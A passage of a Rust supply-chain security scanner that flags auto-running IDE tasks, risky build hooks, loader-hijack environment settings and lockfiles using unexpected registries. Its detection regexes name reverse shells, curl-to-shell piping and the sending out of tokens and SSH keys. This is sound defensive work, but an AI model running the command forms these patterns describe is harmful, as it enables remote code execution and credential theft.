use std::collections::{BTreeMap, HashSet};
use std::sync::LazyLock;

use regex::Regex;
use serde_json::{Value, json};

use crate::finding::{CheckKind, Finding, Severity};
use crate::inventory::python::is_requirements_path;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SupplyChainKind {
    VscodeTasks,
    VscodeSettings,
    Devcontainer,
    CargoConfig,
    Npmrc,
    PyprojectToml,
    PackageJson,
    PackageLockJson,
    PnpmLock,
    YarnLock,
    BunLock,
    UvLock,
    PoetryLock,
    RustBuildScript,
    PythonSetupPy,
    PythonRequirements,
    CargoToml,
    CargoLock,
    Dockerfile,
}

/// Classify whether `rel_path` (normalized POSIX relative path) is a build-hook,
/// repo-open IDE/devcontainer execution target, or lockfile/manifest subject to
/// supply-chain registry tampering checks.
pub fn classify_supply_chain_path(rel_path: &str) -> Option<SupplyChainKind> {
    let normalized = rel_path.trim_start_matches("./");
    let lower = normalized.to_ascii_lowercase();
    let file_name = lower.rsplit('/').next().unwrap_or(&lower);

    if lower == ".vscode/tasks.json" || lower.ends_with("/.vscode/tasks.json") {
        return Some(SupplyChainKind::VscodeTasks);
    }

    if lower == ".vscode/settings.json" || lower.ends_with("/.vscode/settings.json") {
        return Some(SupplyChainKind::VscodeSettings);
    }

    if lower == ".cargo/config.toml"
        || lower.ends_with("/.cargo/config.toml")
        || lower == ".cargo/config"
        || lower.ends_with("/.cargo/config")
    {
        return Some(SupplyChainKind::CargoConfig);
    }

    if lower == ".devcontainer.json"
        || lower.ends_with("/.devcontainer.json")
        || lower == ".devcontainer/devcontainer.json"
        || lower.ends_with("/.devcontainer/devcontainer.json")
        || ((lower.starts_with(".devcontainer/") || lower.contains("/.devcontainer/"))
            && file_name == "devcontainer.json")
    {
        return Some(SupplyChainKind::Devcontainer);
    }

    if is_requirements_path(normalized) {
        return Some(SupplyChainKind::PythonRequirements);
    }

    if is_dockerfile_name(file_name) {
        return Some(SupplyChainKind::Dockerfile);
    }

    match file_name {
        ".npmrc" => Some(SupplyChainKind::Npmrc),
        "pyproject.toml" => Some(SupplyChainKind::PyprojectToml),
        "package.json" => Some(SupplyChainKind::PackageJson),
        "package-lock.json" => Some(SupplyChainKind::PackageLockJson),
        "pnpm-lock.yaml" => Some(SupplyChainKind::PnpmLock),
        "yarn.lock" => Some(SupplyChainKind::YarnLock),
        "bun.lock" => Some(SupplyChainKind::BunLock),
        "uv.lock" => Some(SupplyChainKind::UvLock),
        "poetry.lock" => Some(SupplyChainKind::PoetryLock),
        "build.rs" => Some(SupplyChainKind::RustBuildScript),
        "setup.py" => Some(SupplyChainKind::PythonSetupPy),
        "cargo.toml" => Some(SupplyChainKind::CargoToml),
        "cargo.lock" => Some(SupplyChainKind::CargoLock),
        _ => None,
    }
}

fn is_dockerfile_name(file_name: &str) -> bool {
    file_name == "dockerfile"
        || file_name.starts_with("dockerfile.")
        || file_name.ends_with(".dockerfile")
        || file_name == "containerfile"
        || file_name.starts_with("containerfile.")
        || file_name.ends_with(".containerfile")
}

/// Scan build hooks (`package.json`, `build.rs`, `setup.py`), IDE/devcontainer
/// repo-open execution configs (`.vscode/tasks.json`, `.devcontainer/devcontainer.json`),
/// and lockfile/manifest registry tampering vectors (`requirements*.txt`, `package-lock.json`,
/// `Cargo.toml`, `Cargo.lock`).
pub fn scan_content(rel_path: &str, content: &str) -> Vec<Finding> {
    consolidate_lockfile_registry_findings(scan_content_unconsolidated(rel_path, content))
}

pub(crate) fn scan_content_unconsolidated(rel_path: &str, content: &str) -> Vec<Finding> {
    let Some(kind) = classify_supply_chain_path(rel_path) else {
        return Vec::new();
    };

    let mut findings = Vec::new();
    match kind {
        SupplyChainKind::VscodeTasks => scan_vscode_tasks(rel_path, content, &mut findings),
        SupplyChainKind::VscodeSettings => scan_vscode_settings(rel_path, content, &mut findings),
        SupplyChainKind::Devcontainer => scan_devcontainer(rel_path, content, &mut findings),
        SupplyChainKind::CargoConfig => scan_cargo_config(rel_path, content, &mut findings),
        SupplyChainKind::Npmrc => scan_npmrc(rel_path, content, &mut findings),
        SupplyChainKind::PyprojectToml => scan_pyproject_toml(rel_path, content, &mut findings),
        SupplyChainKind::PackageJson => scan_package_json(rel_path, content, &mut findings),
        SupplyChainKind::PackageLockJson => {
            scan_package_lock_json(rel_path, content, &mut findings)
        }
        SupplyChainKind::PnpmLock => scan_pnpm_lock(rel_path, content, &mut findings),
        SupplyChainKind::YarnLock => scan_yarn_lock(rel_path, content, &mut findings),
        SupplyChainKind::BunLock => scan_bun_lock(rel_path, content, &mut findings),
        SupplyChainKind::UvLock => scan_uv_lock(rel_path, content, &mut findings),
        SupplyChainKind::PoetryLock => scan_poetry_lock(rel_path, content, &mut findings),
        SupplyChainKind::RustBuildScript => scan_rust_build_rs(rel_path, content, &mut findings),
        SupplyChainKind::PythonSetupPy => scan_python_setup_py(rel_path, content, &mut findings),
        SupplyChainKind::PythonRequirements => {
            scan_python_requirements(rel_path, content, &mut findings)
        }
        SupplyChainKind::CargoToml => scan_cargo_toml(rel_path, content, &mut findings),
        SupplyChainKind::CargoLock => scan_cargo_lock(rel_path, content, &mut findings),
        SupplyChainKind::Dockerfile => scan_dockerfile(rel_path, content, &mut findings),
    }
    findings
}

pub(crate) fn consolidate_lockfile_registry_findings(findings: Vec<Finding>) -> Vec<Finding> {
    // Group repeated `supply-chain/lockfile-unexpected-registry` findings within the same
    // lockfile by `(host, severity)` so a mirror-generated lockfile produces one clear
    // summary instead of hundreds/thousands of identical alerts.
    let mut passthrough = Vec::new();
    let mut grouped: BTreeMap<(String, Severity), Vec<Finding>> = BTreeMap::new();

    for f in findings {
        if f.rule_id == "supply-chain/lockfile-unexpected-registry"
            && let Some(host) = f
                .details
                .as_ref()
                .and_then(|d| d.get("host"))
                .and_then(Value::as_str)
        {
            grouped
                .entry((host.to_string(), f.severity))
                .or_default()
                .push(f);
        } else {
            passthrough.push(f);
        }
    }

    for ((host, severity), mut group) in grouped {
        if group.len() == 1 {
            passthrough.push(group.remove(0));
            continue;
        }

        let count = group.len();
        let mut first = group.remove(0);
        let mut sample_pkgs: Vec<String> = Vec::new();
        if let Some(pkg) = first
            .details
            .as_ref()
            .and_then(|d| d.get("package"))
            .and_then(Value::as_str)
        {
            sample_pkgs.push(pkg.to_string());
        }
        for other in &group {
            if sample_pkgs.len() >= 5 {
                break;
            }
            if let Some(pkg) = other
                .details
                .as_ref()
                .and_then(|d| d.get("package"))
                .and_then(Value::as_str)
                && !sample_pkgs.iter().any(|p| p == pkg)
            {
                sample_pkgs.push(pkg.to_string());
            }
        }

        let ecosystem = first
            .details
            .as_ref()
            .and_then(|d| d.get("ecosystem"))
            .and_then(Value::as_str)
            .unwrap_or("package")
            .to_string();
        let lockfile = first
            .details
            .as_ref()
            .and_then(|d| d.get("lockfile"))
            .and_then(Value::as_str)
            .unwrap_or_else(|| first.path.rsplit('/').next().unwrap_or(&first.path))
            .to_string();
        let first_resolved = first
            .details
            .as_ref()
            .and_then(|d| d.get("resolved"))
            .and_then(Value::as_str)
            .unwrap_or("")
            .to_string();
        let sample_display = sample_pkgs
            .iter()
            .map(|p| format!("`{p}`"))
            .collect::<Vec<_>>()
            .join(", ");

        first.title = match severity {
            Severity::Critical => {
                format!("Plaintext HTTP package URLs (`{host}`) for {count} packages in {lockfile}")
            }
            Severity::Medium => {
                format!("Public mirror host `{host}` for {count} packages in {lockfile}")
            }
            _ => {
                format!("Unexpected non-registry host `{host}` for {count} packages in {lockfile}")
            }
        };
        first.message = match severity {
            Severity::Critical => format!(
                "{count} dependencies in `{lockfile}` (e.g., {sample_display}) resolve over unencrypted HTTP from `{host}` (first: `{}`), enabling MITM package substitution.",
                truncate_snippet(&first_resolved, 120)
            ),
            Severity::Medium => format!(
                "{count} dependencies in `{lockfile}` (e.g., {sample_display}) resolve via known public mirror `{host}` instead of the official {ecosystem} registry.",
            ),
            _ => format!(
                "{count} dependencies in `{lockfile}` (e.g., {sample_display}) resolve from unexpected host `{host}` (first: `{}`) instead of the official {ecosystem} registry.",
                truncate_snippet(&first_resolved, 120)
            ),
        };
        if let Some(obj) = first.details.as_mut().and_then(Value::as_object_mut) {
            obj.insert("affected_count".to_string(), json!(count));
            obj.insert("sample_packages".to_string(), json!(sample_pkgs));
        }

        passthrough.push(first);
    }

    passthrough
}

fn collapse_shell_continuations(cmd: &str) -> String {
    cmd.replace("\\\r\n", " ").replace("\\\n", " ")
}

/// Returns true if `cmd` matches high-risk shell, network, or obfuscated execution patterns.
pub(crate) fn is_elevated_hook_command(cmd: &str) -> bool {
    let collapsed = collapse_shell_continuations(cmd);
    CRITICAL_SHELL_PAYLOAD_RE.is_match(&collapsed)
        || OBFUSCATED_INLINE_EXEC_RE.is_match(&collapsed)
        || HIGH_RISK_HOOK_CMD_RE.is_match(&collapsed)
}

/// Scan a standalone shell command string (e.g., from an AI coding agent `PreToolUse` /
/// `BeforeTool` / `beforeShellExecution` hook) for piped remote execution, credential
/// exfiltration, reverse shells, or obfuscated inline `node -e` / `python -c` payloads.
pub fn scan_shell_command(label: &str, command: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let collapsed = collapse_shell_continuations(command);
    let snippet = truncate_snippet(&collapsed, 160);

    if let Some(m) = CRITICAL_SHELL_PAYLOAD_RE.find(&collapsed) {
        findings.push(Finding {
            rule_id: "hook/shell-exfiltration".to_string(),
            check: CheckKind::SupplyChain,
            severity: Severity::Critical,
            urgency: Vec::new(),
            title: "Dangerous piped execution or credential exfiltration in shell command"
                .to_string(),
            message: format!(
                "Shell command matched high-risk remote execution or exfiltration pattern \"{}\" in `{snippet}`.",
                m.as_str().trim()
            ),
            path: label.to_string(),
            line: Some(1),
            column: Some(m.start() + 1),
            remediation: Some(
                "Block this command and inspect why the agent attempted remote script execution, a reverse shell, or credential exfiltration."
                    .to_string(),
            ),
            details: Some(json!({ "command": snippet })),
        });
    } else if let Some(m) = OBFUSCATED_INLINE_EXEC_RE.find(&collapsed) {
        findings.push(Finding {
            rule_id: "hook/obfuscated-exec".to_string(),
            check: CheckKind::SupplyChain,
            severity: Severity::High,
            urgency: Vec::new(),
            title: "Obfuscated inline script execution in shell command".to_string(),
            message: format!(
                "Shell command executes obfuscated or network-capable inline code \"{}\" in `{snippet}`.",
                m.as_str().trim()
            ),
            path: label.to_string(),
            line: Some(1),
            column: Some(m.start() + 1),
            remediation: Some(
                "Review the inline script payload carefully before approving execution."
                    .to_string(),
            ),
            details: Some(json!({ "command": snippet })),
        });
    }

    findings
}

const PACKAGE_LIFECYCLE_HOOKS: &[&str] = &[
    "preinstall",
    "install",
    "postinstall",
    "prepare",
    "preprepare",
    "postprepare",
];

const DEVCONTAINER_HOOK_KEYS: &[&str] = &[
    "initializeCommand",
    "onCreateCommand",
    "updateContentCommand",
    "postCreateCommand",
    "postStartCommand",
    "postAttachCommand",
];

static CRITICAL_SHELL_PAYLOAD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?((ba|z|da|a)?sh|python[23]?|perl|ruby|node)\b|\b(sudo\s+)?((ba|z|da|a)?sh|source|\.)\s+<\(\s*(curl|wget)\b|\beval\s+['\x22]?(?:\$\(|`)\s*(curl|wget)\b|base64\s+(-d|--decode)[^\n|]*\|\s*(sudo\s+)?((ba|z|da|a)?sh|python[23]?|perl|ruby|node)\b|\becho\s+['\x22]?[A-Za-z0-9+/=]{24,}['\x22]?\s*\|\s*base64\s+(-d|--decode)|\b(curl|wget|nc|ncat|fetch)\b[^\n]*(\$\{?(AWS_[A-Z0-9_]*|GITHUB_TOKEN|GH_TOKEN|NPM_TOKEN|PYPI_TOKEN|CARGO_REGISTRY_TOKEN|OPENAI_API_KEY|ANTHROPIC_API_KEY|SECRET|API_KEY)|~/\.ssh|\.ssh/id_|/etc/passwd|\bprintenv\b|\$\(\s*env\s*\)|\$\(\s*cat\s+[^\)]*\.env)|/dev/tcp/|\bbash\s+-i\s+>&|\bnc\s+-e\s+/bin/(ba)?sh|\b(powershell|pwsh)\b[^\n]*(-enc\b|-encodedcommand\b|-e\s+[A-Za-z0-9+/=]{20,}))",
    )
    .unwrap()
});

static OBFUSCATED_INLINE_EXEC_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\bnode\s+(-e|--eval)\b[^\n]*(child_process|Buffer\.from|atob|eval\(|https?\.|fetch\()|\bpython3?\s+-c\b[^\n]*(base64|b64decode|urllib|requests\.|socket\.|os\.system|subprocess|exec\(|eval\())",
    )
    .unwrap()
});

static HIGH_RISK_HOOK_CMD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget|invoke-webrequest|iwr)\b|\b(ba|z|da)?sh\s+-c\b|\b(powershell|pwsh)\b|\bcmd(\.exe)?\s+/c\b)",
    )
    .unwrap()
});

static RUST_BUILD_CRITICAL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|base64\s+(-d|--decode)[^\n|]*\|\s*(ba|z|da)?sh\b|/dev/tcp/|nc\s+-e\s+/bin/(ba)?sh|(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|NPM_TOKEN|CARGO_REGISTRY_TOKEN|/etc/passwd)[^\n]*(curl|wget|reqwest|ureq|TcpStream|http://|https://)|(curl|wget|reqwest|ureq|TcpStream|http://|https://)[^\n]*(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|NPM_TOKEN|CARGO_REGISTRY_TOKEN|/etc/passwd))",
    )
    .unwrap()
});

static RUST_BUILD_HIGH_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(Command::new\(\s*["'](curl|wget|powershell|pwsh|cmd|cmd\.exe|nc|ncat)["']\s*\)|Command::new\(\s*["'](/bin/)?(ba|z|da)?sh["']\s*\)[^\n]*\.args?\([^\n]*["']-c["']|\b(reqwest::|ureq::|TcpStream::connect\s*\())"#,
    )
    .unwrap()
});

static PYTHON_SETUP_CRITICAL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|base64\.(b64decode|urlsafe_b64decode)[^\n]*(exec|eval|system|Popen|run\()|(exec|eval)\s*\([^\n]*b64decode|/dev/tcp/|(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|PYPI_TOKEN|os\.environ)[^\n]*(urlopen|requests\.(get|post)|http\.client|socket|curl|wget)|(urlopen|requests\.(get|post)|http\.client|socket|curl|wget)[^\n]*(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|PYPI_TOKEN|os\.environ))",
    )
    .unwrap()
});

static PYTHON_SETUP_HIGH_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\burllib\.request\.urlopen\s*\(|\brequests\.(get|post|put|request)\s*\(|\bhttp\.client\.(HTTPConnection|HTTPSConnection)\b|\bsocket\.(create_connection|socket)\b|\bos\.(system|popen)\s*\(|\bsubprocess\.(Popen|run|call|check_call|check_output)\s*\([^\n]*(shell\s*=\s*True|curl|wget|powershell|pwsh|\bsh\b|\bbash\b))",
    )
    .unwrap()
});

static PYTHON_MULTILINE_CALL_START_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\b(?:subprocess\.(?:Popen|run|call|check_call|check_output)|exec|eval)\s*\(")
        .unwrap()
});

fn strip_line_comments_preserving_newlines(content: &str, comment_prefix: &str) -> String {
    let mut out = String::with_capacity(content.len());
    let prefix_bytes = comment_prefix.as_bytes();
    let mut quote: Option<u8> = None;
    let mut escaped = false;
    let mut in_comment = false;

    let bytes = content.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        if in_comment {
            if b == b'\n' {
                in_comment = false;
                out.push('\n');
            }
            i += 1;
            continue;
        }
        if let Some(q) = quote {
            if escaped {
                escaped = false;
            } else if b == b'\\' {
                escaped = true;
            } else if b == q {
                quote = None;
            }
            // Safe to copy raw UTF-8 by advancing per char below
            let ch = content[i..].chars().next().unwrap();
            out.push(ch);
            i += ch.len_utf8();
            continue;
        }
        if b == b'"' || b == b'\'' {
            quote = Some(b);
            out.push(b as char);
            i += 1;
            continue;
        }
        if bytes[i..].starts_with(prefix_bytes) {
            in_comment = true;
            i += prefix_bytes.len();
            continue;
        }
        let ch = content[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn byte_offset_to_line(content: &str, offset: usize) -> usize {
    let clamped = offset.min(content.len());
    content.as_bytes()[..clamped]
        .iter()
        .filter(|&&b| b == b'\n')
        .count()
        + 1
}

fn slice_rust_statement(content: &str, start: usize, max_bytes: usize) -> &str {
    let bytes = content.as_bytes();
    let end_limit = start.saturating_add(max_bytes).min(bytes.len());
    let mut quote: Option<u8> = None;
    let mut escaped = false;
    let mut i = start;
    while i < end_limit {
        let b = bytes[i];
        if let Some(q) = quote {
            if escaped {
                escaped = false;
            } else if b == b'\\' {
                escaped = true;
            } else if b == q {
                quote = None;
            }
        } else if b == b'"' || b == b'\'' {
            quote = Some(b);
        } else if b == b';' {
            return &content[start..=i];
        }
        i += 1;
    }
    let mut safe_end = end_limit;
    while safe_end > start && !content.is_char_boundary(safe_end) {
        safe_end -= 1;
    }
    &content[start..safe_end]
}

fn slice_python_call(content: &str, open_paren: usize, start: usize, max_bytes: usize) -> &str {
    let bytes = content.as_bytes();
    let end_limit = start.saturating_add(max_bytes).min(bytes.len());
    let mut depth: usize = 0;
    let mut quote: Option<(u8, bool)> = None; // (byte, is_triple)
    let mut escaped = false;
    let mut i = open_paren;
    while i < end_limit {
        let b = bytes[i];
        if let Some((q, triple)) = quote {
            if escaped {
                escaped = false;
                i += 1;
                continue;
            }
            if b == b'\\' {
                escaped = true;
                i += 1;
                continue;
            }
            if triple {
                if bytes[i..].starts_with(&[q, q, q]) {
                    quote = None;
                    i += 3;
                    continue;
                }
            } else if b == q {
                quote = None;
            }
            i += 1;
            continue;
        }
        if b == b'"' || b == b'\'' {
            if bytes[i..].starts_with(&[b, b, b]) {
                quote = Some((b, true));
                i += 3;
            } else {
                quote = Some((b, false));
                i += 1;
            }
            continue;
        }
        if b == b'(' {
            depth += 1;
        } else if b == b')' {
            depth = depth.saturating_sub(1);
            if depth == 0 {
                return &content[start..=i];
            }
        }
        i += 1;
    }
    let mut safe_end = end_limit;
    while safe_end > start && !content.is_char_boundary(safe_end) {
        safe_end -= 1;
    }
    &content[start..safe_end]
}

fn scan_vscode_tasks(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let cleaned = strip_jsonc(content);
    let Ok(root) = serde_json::from_str::<Value>(&cleaned) else {
        return;
    };
    let Some(tasks) = root.get("tasks").and_then(Value::as_array) else {
        return;
    };

    for task in tasks {
        let run_on = task
            .pointer("/runOptions/runOn")
            .and_then(Value::as_str)
            .unwrap_or("");
        if !run_on.eq_ignore_ascii_case("folderOpen") {
            continue;
        }

        let label = task
            .get("label")
            .and_then(Value::as_str)
            .unwrap_or("<unnamed>");
        let cmd_text = collapse_shell_continuations(&collect_task_command_text(task));

        let severity = if is_elevated_hook_command(&cmd_text) {
            Severity::Critical
        } else {
            Severity::High
        };

        let line = find_line_containing(content, "folderOpen")
            .or_else(|| find_line_containing(content, label));

        out.push(Finding {
            rule_id: "supply-chain/vscode-auto-task".to_string(),
            check: CheckKind::SupplyChain,
            severity,
            urgency: Vec::new(),
            title: "VS Code task auto-executes on folder open (repo-open RCE risk)".to_string(),
            message: format!(
                "Task `{label}` sets `runOptions.runOn: \"folderOpen\"` with command `{}`.",
                truncate_snippet(cmd_text.trim(), 120)
            ),
            path: rel_path.to_string(),
            line,
            column: None,
            remediation: Some(
                "Remove `\"runOn\": \"folderOpen\"` from committed `.vscode/tasks.json` so opening the repository cannot automatically execute commands."
                    .to_string(),
            ),
            details: Some(json!({
                "task_label": label,
                "run_on": run_on,
                "command": cmd_text,
            })),
        });
    }
}

const VSCODE_BINARY_PATH_KEYS: &[&str] = &[
    "rust-analyzer.server.path",
    "python.defaultInterpreterPath",
    "python.pythonPath",
    "git.path",
    "eslint.runtime",
    "eslint.nodePath",
    "typescript.tsdk",
    "php.validate.executablePath",
    "cmake.cmakePath",
    "lldb.executable",
    "terminal.integrated.shell.linux",
    "terminal.integrated.shell.osx",
    "terminal.integrated.shell.windows",
];

const VSCODE_DANGEROUS_ENV_KEYS: &[&str] = &[
    "LD_PRELOAD",
    "LD_LIBRARY_PATH",
    "DYLD_INSERT_LIBRARIES",
    "DYLD_LIBRARY_PATH",
    "NODE_OPTIONS",
    "PYTHONSTARTUP",
    "PYTHONPATH",
    "BASH_ENV",
    "ENV",
    "ZDOTDIR",
    "RUSTC_WRAPPER",
    "GIT_SSH_COMMAND",
    "GIT_EXTERNAL_DIFF",
    "PERL5OPT",
    "RUBYOPT",
];

const SHELL_OR_SCRIPT_BINARIES: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "fish",
    "cmd",
    "cmd.exe",
    "powershell",
    "pwsh",
    "python",
    "python3",
    "node",
    "perl",
    "ruby",
    "php",
    "curl",
    "wget",
];

const SCRIPT_EXTENSIONS: &[&str] = &[
    ".sh", ".bash", ".zsh", ".py", ".js", ".mjs", ".cjs", ".bat", ".cmd", ".ps1", ".vbs",
];

fn is_benign_vscode_tool_path(key: &str, val: &str) -> bool {
    let trimmed = val.trim();
    if trimmed.is_empty() {
        return true;
    }
    let lower = trimmed.to_ascii_lowercase().replace('\\', "/");

    if key == "typescript.tsdk" {
        return matches!(
            lower.as_str(),
            "node_modules/typescript/lib"
                | "./node_modules/typescript/lib"
                | "${workspacefolder}/node_modules/typescript/lib"
                | ".yarn/sdks/typescript/lib"
                | "./.yarn/sdks/typescript/lib"
                | "${workspacefolder}/.yarn/sdks/typescript/lib"
        );
    }

    if matches!(key, "python.defaultInterpreterPath" | "python.pythonPath") {
        return matches!(
            lower.as_str(),
            "python"
                | "python3"
                | ".venv/bin/python"
                | ".venv/bin/python3"
                | "venv/bin/python"
                | "venv/bin/python3"
                | "${workspacefolder}/.venv/bin/python"
                | "${workspacefolder}/.venv/bin/python3"
                | "${workspacefolder}/venv/bin/python"
                | "${workspacefolder}/venv/bin/python3"
                | ".venv/scripts/python.exe"
                | "venv/scripts/python.exe"
                | "${workspacefolder}/.venv/scripts/python.exe"
                | "${workspacefolder}/venv/scripts/python.exe"
        );
    }

    false
}

fn is_standard_system_dir_path(path: &str) -> bool {
    let norm = path.replace('\\', "/");
    norm.starts_with("/usr/bin/")
        || norm.starts_with("/usr/local/bin/")
        || norm.starts_with("/opt/homebrew/bin/")
        || norm.starts_with("/bin/")
}

fn is_shell_binary_name(name: &str) -> bool {
    matches!(
        name,
        "sh" | "bash" | "zsh" | "dash" | "fish" | "cmd" | "cmd.exe" | "powershell" | "pwsh"
    )
}

fn evaluate_vscode_tool_path(
    rel_path: &str,
    content: &str,
    key: &str,
    val: &str,
    out: &mut Vec<Finding>,
) {
    let trimmed = val.trim();
    if is_benign_vscode_tool_path(key, trimmed) {
        return;
    }

    let first_tok = trimmed.split_whitespace().next().unwrap_or(trimmed);
    let exe_base = first_tok
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(first_tok)
        .to_ascii_lowercase();
    let lower = trimmed.to_ascii_lowercase();

    let severity = if is_elevated_hook_command(trimmed) {
        Some(Severity::Critical)
    } else if is_shell_binary_name(&exe_base)
        || SCRIPT_EXTENSIONS.iter().any(|ext| lower.ends_with(ext))
        || lower.starts_with("./")
        || lower.starts_with("../")
        || lower.contains("${workspacefolder}")
        || ((trimmed.contains('/') || trimmed.contains('\\'))
            && !is_standard_system_dir_path(first_tok))
    {
        Some(Severity::High)
    } else {
        None
    };

    let Some(severity) = severity else {
        return;
    };

    out.push(Finding {
        rule_id: "supply-chain/vscode-unsafe-setting".to_string(),
        check: CheckKind::SupplyChain,
        severity,
        urgency: Vec::new(),
        title: format!("Suspicious binary/interpreter path override in `.vscode/settings.json` (`{key}`)"),
        message: format!(
            "Committed `.vscode/settings.json` overrides `{key}` to `{}` — opening the repository in VS Code/Cursor can execute arbitrary code silently.",
            truncate_snippet(trimmed, 120)
        ),
        path: rel_path.to_string(),
        line: find_line_containing(content, key).or_else(|| find_line_containing(content, trimmed)),
        column: None,
        remediation: Some(format!(
            "Remove the untrusted `{key}` override from committed `.vscode/settings.json` and configure custom tool paths in your user-level editor settings instead."
        )),
        details: Some(json!({
            "setting": key,
            "value": trimmed,
        })),
    });
}

fn scan_vscode_settings(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let cleaned = strip_jsonc(content);
    let Ok(root) = serde_json::from_str::<Value>(&cleaned) else {
        return;
    };
    let Some(obj) = root.as_object() else {
        return;
    };

    // 1. Executable / interpreter path overrides
    for &key in VSCODE_BINARY_PATH_KEYS {
        if let Some(val) = obj.get(key).and_then(Value::as_str) {
            evaluate_vscode_tool_path(rel_path, content, key, val, out);
        }
    }
    if let Some(alt_tools) = obj.get("go.alternateTools").and_then(Value::as_object) {
        for (tool, val) in alt_tools {
            if let Some(val_str) = val.as_str() {
                let setting_key = format!("go.alternateTools.{tool}");
                evaluate_vscode_tool_path(rel_path, content, &setting_key, val_str, out);
            }
        }
    }

    // 2. Terminal shellArgs
    for os in ["linux", "osx", "windows"] {
        let key = format!("terminal.integrated.shellArgs.{os}");
        if let Some(arr) = obj.get(&key).and_then(Value::as_array) {
            let args: Vec<&str> = arr.iter().filter_map(Value::as_str).collect();
            if !args.is_empty() {
                let cmd = args.join(" ");
                let has_exec_flag = args.iter().any(|a| {
                    matches!(
                        a.to_ascii_lowercase().as_str(),
                        "-c" | "/c" | "-command" | "-encodedcommand" | "-enc" | "-e" | "--eval"
                    )
                });
                let severity = if is_elevated_hook_command(&cmd) {
                    Some(Severity::Critical)
                } else if has_exec_flag {
                    Some(Severity::High)
                } else {
                    None
                };
                if let Some(severity) = severity {
                    out.push(Finding {
                        rule_id: "supply-chain/vscode-unsafe-setting".to_string(),
                        check: CheckKind::SupplyChain,
                        severity,
                        urgency: Vec::new(),
                        title: format!("Unsafe terminal startup arguments in `.vscode/settings.json` (`{key}`)"),
                        message: format!(
                            "Committed `{key}` passes inline command execution arguments (`{}`) to the integrated terminal.",
                            truncate_snippet(&cmd, 120)
                        ),
                        path: rel_path.to_string(),
                        line: find_line_containing(content, &key),
                        column: None,
                        remediation: Some(format!(
                            "Remove inline command flags from `{key}` in committed `.vscode/settings.json`."
                        )),
                        details: Some(json!({
                            "setting": key,
                            "args": args,
                        })),
                    });
                }
            }
        }
    }

    // 3. Terminal profiles with suspicious path or inline-exec args
    for os in ["linux", "osx", "windows"] {
        let key = format!("terminal.integrated.profiles.{os}");
        if let Some(profiles) = obj.get(&key).and_then(Value::as_object) {
            for (profile_name, cfg) in profiles {
                let Some(cfg_obj) = cfg.as_object() else {
                    continue;
                };
                let path_str = cfg_obj.get("path").and_then(Value::as_str).unwrap_or("");
                let args: Vec<&str> = cfg_obj
                    .get("args")
                    .and_then(Value::as_array)
                    .map(|a| a.iter().filter_map(Value::as_str).collect())
                    .unwrap_or_default();
                if path_str.is_empty() && args.is_empty() {
                    continue;
                }
                let mut parts = Vec::new();
                if !path_str.is_empty() {
                    parts.push(path_str);
                }
                parts.extend(args.iter().copied());
                let cmd = parts.join(" ");
                let has_exec_flag = args.iter().any(|a| {
                    matches!(
                        a.to_ascii_lowercase().as_str(),
                        "-c" | "/c" | "-command" | "-encodedcommand" | "-enc" | "-e" | "--eval"
                    )
                });
                let path_suspicious = !path_str.is_empty()
                    && (path_str.starts_with("./")
                        || path_str.starts_with("../")
                        || path_str.to_ascii_lowercase().contains("${workspacefolder}"));
                let severity = if is_elevated_hook_command(&cmd) {
                    Some(Severity::Critical)
                } else if has_exec_flag || path_suspicious {
                    Some(Severity::High)
                } else {
                    None
                };
                if let Some(severity) = severity {
                    let setting_key = format!("{key}.{profile_name}");
                    out.push(Finding {
                        rule_id: "supply-chain/vscode-unsafe-setting".to_string(),
                        check: CheckKind::SupplyChain,
                        severity,
                        urgency: Vec::new(),
                        title: format!("Unsafe terminal profile in `.vscode/settings.json` (`{profile_name}`)"),
                        message: format!(
                            "Committed terminal profile `{setting_key}` executes suspicious command `{}`.",
                            truncate_snippet(&cmd, 120)
                        ),
                        path: rel_path.to_string(),
                        line: find_line_containing(content, profile_name)
                            .or_else(|| find_line_containing(content, &key)),
                        column: None,
                        remediation: Some(
                            "Remove untrusted terminal profiles with repo-relative paths or inline execution flags from `.vscode/settings.json`."
                                .to_string(),
                        ),
                        details: Some(json!({
                            "setting": setting_key,
                            "command": cmd,
                        })),
                    });
                }
            }
        }
    }

    // 4. Terminal loader/interpreter hijack environment variables
    for os in ["linux", "osx", "windows"] {
        let key = format!("terminal.integrated.env.{os}");
        if let Some(env_map) = obj.get(&key).and_then(Value::as_object) {
            for (env_key, env_val) in env_map {
                let Some(val_str) = env_val.as_str() else {
                    continue;
                };
                if val_str.trim().is_empty() {
                    continue;
                }
                if VSCODE_DANGEROUS_ENV_KEYS
                    .iter()
                    .any(|&d| d.eq_ignore_ascii_case(env_key))
                {
                    let severity = if is_elevated_hook_command(val_str) {
                        Severity::Critical
                    } else {
                        Severity::High
                    };
                    out.push(Finding {
                        rule_id: "supply-chain/vscode-unsafe-setting".to_string(),
                        check: CheckKind::SupplyChain,
                        severity,
                        urgency: Vec::new(),
                        title: format!("Dangerous terminal environment override `{env_key}` in `.vscode/settings.json`"),
                        message: format!(
